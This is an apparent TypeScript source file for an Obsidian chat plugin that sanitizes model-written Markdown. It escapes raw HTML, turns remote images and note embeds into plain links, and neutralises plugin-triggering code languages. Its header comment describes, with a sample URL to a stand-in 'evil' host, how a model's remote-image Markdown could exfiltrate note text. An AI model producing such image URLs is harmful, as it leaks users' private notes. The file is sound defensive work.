/**
 * Makes model-written Markdown safe to render in the chat with Obsidian's
 * Markdown renderer.
 *
 * Threats handled:
 * - Data exfiltration through remote images (`![](https://evil/?q=<note text>)`)
 *   which the renderer would fetch automatically.
 * - Raw HTML (`<img>`, `<iframe>`, event handlers, …).
 * - Embeds (`![[Other note]]`) that would pull unshared note content into the view.
 * - Code blocks whose language triggers a plugin processor (e.g. `dataviewjs`),
 *   which could execute code or query the vault.
 */

const SAFE_CODE_LANGUAGES = new Set([
  'text', 'txt', 'plain', 'markdown', 'md', 'js', 'javascript', 'ts', 'typescript', 'jsx', 'tsx', 'json', 'yaml', 'yml',
  'toml', 'ini', 'xml', 'html', 'css', 'scss', 'python', 'py', 'bash', 'sh', 'shell', 'powershell', 'ps1', 'sql', 'java',
  'kotlin', 'c', 'cpp', 'csharp', 'cs', 'go', 'rust', 'ruby', 'php', 'swift', 'dart', 'diff', 'latex', 'tex', 'r',
]);

const FENCE = /^([ \t]{0,3})(`{3,}|~{3,})(.*)$/;

/**
 * Sanitizes Markdown produced by the model before it is rendered.
 *
 * @param markdown - Untrusted Markdown text.
 * @returns Markdown without raw HTML, remote or local embeds and with neutralized code block languages.
 */
export function sanitizeChatMarkdown(markdown: string): string {
  const lines = markdown.replace(/\r\n?/g, '\n').split('\n');
  const out: string[] = [];
  let fence: { marker: string } | null = null;

  for (const line of lines) {
    const fenceMatch = FENCE.exec(line);
    if (fence) {
      if (fenceMatch && fenceMatch[2][0] === fence.marker[0] && fenceMatch[2].length >= fence.marker.length && fenceMatch[3].trim() === '') {
        fence = null;
      }
      out.push(line);
      continue;
    }
    if (fenceMatch) {
      fence = { marker: fenceMatch[2] };
      const info = fenceMatch[3].trim().split(/\s+/)[0]?.toLowerCase() ?? '';
      const language = SAFE_CODE_LANGUAGES.has(info) ? info : info.length > 0 ? 'text' : '';
      out.push(`${fenceMatch[1]}${fenceMatch[2]}${language}`);
      continue;
    }
    out.push(sanitizeInline(line));
  }
  if (fence) {
    out.push(fence.marker);
  }
  return out.join('\n');
}

function sanitizeInline(line: string): string {
  // Split on inline code spans so their content stays literal.
  const parts = line.split(/(`+[^`]*`+)/);
  return parts
    .map((part, index) => (index % 2 === 1 ? part : sanitizeText(part)))
    .join('');
}

function sanitizeText(text: string): string {
  // Escaping "<" is enough to prevent any HTML tag; ">" stays so blockquotes keep working.
  return text
    .replace(/</g, '&lt;')
    .replace(/!\[\[([^\]]*)\]\]/g, '[[$1]]')
    .replace(/!\[([^\]]*)\]\(([^)]*)\)/g, (_m, alt: string, url: string) => `[Bild: ${alt || 'ohne Titel'}](${url})`)
    .replace(/!\[([^\]]*)\]\[([^\]]*)\]/g, '[Bild: $1][$2]');
}
